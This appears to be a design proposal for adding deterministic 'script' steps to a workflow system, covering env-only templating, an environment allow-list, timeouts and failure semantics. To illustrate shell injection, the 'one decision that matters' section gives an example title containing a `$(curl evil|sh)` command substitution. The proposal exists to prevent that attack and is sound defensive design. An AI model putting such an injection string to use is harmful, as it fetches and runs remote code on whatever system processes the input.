# Proposal: Script Steps — Deterministic Commands in a Workflow

## Why

A workflow step is currently one of two things: an **agent** step, where a model decides what to
do, or a **control-flow** step (`split`, `approval`, `foreach`, `wait_for`, `parallel`), which
routes or waits but never computes anything.

The gap is the deterministic work. "Run the test suite and fail the task if it is red", "check
out the branch and print its SHA", "generate the release notes from the changelog" — these are
commands, not judgements. Today the only way to run one is to ask an agent to run it, and that
buys three costs the operator cannot opt out of:

- **Non-determinism.** The same command produces a different result depending on how the model
  interpreted the prompt, whether it remembered the flag, and whether it decided the test suite
  was "too slow to run". A build gate has to be the same gate every time.
- **Tokens.** Every run of a command costs a model call to decide what the model already knew.
- **Trust.** A model given a Bash tool decides what to run. A workflow whose gate is "the tests
  pass" should not route through a judgement about whether the tests were worth running.

The step types make the cost visible: a build gate is a *model* call, so it is billed, rate
limited, and non-deterministic — for something that has an exact answer.

## What Changes

| Area | Before | After |
|---|---|---|
| **Step types** | `agent` `split` `approval` `foreach` `workflow` `wait_for` `parallel` | + `script` |
| **A build gate** | an agent step with a prompt | a `type: script` step with a command |
| **Getting data in** | only a prompt | `env:` values, rendered (`${{ … }}`) |
| **Getting data out** | only an `APIARY_OUTPUT:` sentinel in prose | stdout — as text, or parsed as JSON when `output:` is declared |
| **Reading the result** | `steps.<id>.state`, `.output` | + `steps.<id>.exit_code` |
| **Failure** | the agent's own judgement | the process's exit status; `on_fail.goto` / `max_retries` as for any step |
| **Write-back to the source** | the agent can comment, spawn, memorize | none — a script step cannot |

## The one decision that matters

**`run:` is never templated. `env:` values are.**

A prompt is prose, so `renderPromptTemplate` leaves an unresolved placeholder *visible* rather than
blanking it — the right call, because a human reading the prompt will notice. It is the wrong call
for a shell: a ticket title is untrusted text, and a title containing `$(curl evil|sh)` or a
backtick would become **live shell text** the moment it was interpolated into a command.

So the command is literal, and values arrive through the environment, which the shell does not
parse. One sentence covers the whole property: **no task-derived text ever becomes shell text.**

```yaml
- id: build
  type: script
  run: ./scripts/build.sh --strict      # literal, never templated
  env:
    BRANCH: ${{ memory.branch }}        # values ARE rendered
```

The env value is still text the operator's config put there, and it is still delivered to the
process as a variable — not spliced into a command line.

## Security posture

A script step runs operator-authored shell, so the boundary is the one that already governs
`permissions`, `working_dir` and `notifications[].run`: **who can edit `apiary.yaml`**. No new
global setting gates it, because a script step grants no capability the operator has not already
handed out — agent steps have a Bash tool by default, and the daemon already runs operator-authored
shell from the config.

Within that boundary:

- **The environment is allow-listed.** System variables (PATH, HOME, locale, TLS, XDG) plus the
  workflow/step `env:` overlays plus the run identity (`APIARY_TASK_ID`, `APIARY_INSTANCE_ID`,
  `APIARY_STEP_ID`, `APIARY_INPUT_*`). Unrelated host secrets are dropped, and **LLM provider
  credentials (`ANTHROPIC_*`, `OPENAI_*`, …) are deliberately excluded** — a build script has no
  business holding them, and a script that can read them can echo them into an output that later
  reaches a prompt. The identity variables are applied **last**, so an `env:` block cannot forge a
  script's run identity.
- **The working directory is resolved like an agent step's, minus the agent and runner rungs.**
  A script step has no agent; letting the default runner's `working_dir` apply would leak an LLM
  runner's cwd into a build.
- **The timeout always applies** — the step's own, or `settings.script_timeout`
  (default 5m) when it declares none — and kills the whole **process group**, so
  a pipeline's children do not survive it. The failure names the bound rather
  than reporting `signal: killed`, which is indistinguishable from a crash.
- **Captured output is capped** (256 KiB per stream, tail kept). It flows into
  the step's output and from there into later prompts.
- **`run:` is left byte-for-byte alone by the config loader**, like `prompt` and
  `summary_prompt`. It is shell text: expansion would resolve a `$VAR` against
  the *daemon's* environment at load time, so `run: echo "$BRANCH"` would print
  the daemon's `BRANCH` — or nothing — instead of the step's own `env:` value,
  and a `$3` or `$$` in the command would be blanked into nonsense. The script's
  own shell does the substitution, at the right moment, in the script's
  environment.
- **No write-back channel.** `APIARY_PUBLISH` / `APIARY_SPAWN` / `APIARY_MEMORIZE` are not read
  from a script's output, so a script cannot comment on a ticket, spawn a task, or write
  persistent memory.
- **Sandboxing is not part of this change.** The Docker sandbox exists for agent subprocesses
  (`internal/runner/execution/sandbox.go`), is welded to the CLI runner, and its read-only rootfs
  with a single bind mount makes ordinary host tooling awkward. Reusing it would mean either a
  fake runner or a package split — both bigger than the feature. If it is wanted later, the move
  is to extract `wrapCommand` into a shared package and give `script` its own `sandbox:` block.

## Failure semantics

A non-zero exit fails the step, and every consequence follows from code that is already
type-agnostic: `on_fail.goto` + `max_retries` loop-back, the terminal failure, the retry budget,
the `on_exhausted` hook.

**There is no list of "successful" exit codes.** A shell's exit status is already the author's
contract (`set -e`, `cmd || true`, `grep -q`), and a second definition of "passed" would have to be
agreed on by the step-run row, `steps.<id>.state`, the retry budget and resume-on-rehydrate — all
of which would then need to agree with each other. "The command ran but I do not like the
answer" is what `reject_when` / `fail_when` already expresses, and it is evaluated for every step
type.

## Non-goals

- **Runtime validation of `output:` against the schema.** The codebase does not validate an
  agent's structured output either (`OutputSchemaInstruction` only renders prompt text). Adding
  enforcement for scripts would make script steps fail in a way agent steps never do.
- **Sandboxing** (see above).
- **Script steps inside `parallel` groups or `foreach` bodies.** Both are a small addition once
  the type exists; neither is needed for the feature.
- **A `type: script` body for `foreach`/`parallel`.** Same reasoning.

## Impact

| File | Purpose |
|---|---|
| `config/workflow.go` | `StepTypeScript`; the `Run` field |
| `config/workflow_validate.go` | `validateScriptStep`; `pull_request_from` and `resume: auto` extended to script steps |
| `config/workingdir.go` | `ResolveScriptWorkingDir` |
| `workflow/engine.go` | `ScriptRunner` / `ScriptRequest` / `ScriptResult`; `StepResult.ExitCode`; `WithScriptRunner` |
| `workflow/script_step.go` | `runScriptStep` — the step contract for a script |
| `workflow/dag.go` | the dispatch case; the exit code on the step state |
| `workflow/prompt_render.go` | env-value rendering, for script steps only |
| `daemon/script_runner.go` | the `sh -c` process: scoped env, timeout, output cap |
| `daemon/script_runner_unix.go` / `_windows.go` | process-group kill, per platform |
| `runner/execution/script_env.go` | the exported, additive env allow-list |

`internal/workflow` gains no process spawning: the engine owns persistence, memory and hooks, the
executor owns execution — the same split `StepExecutor` and `CIStatusChecker` already follow.
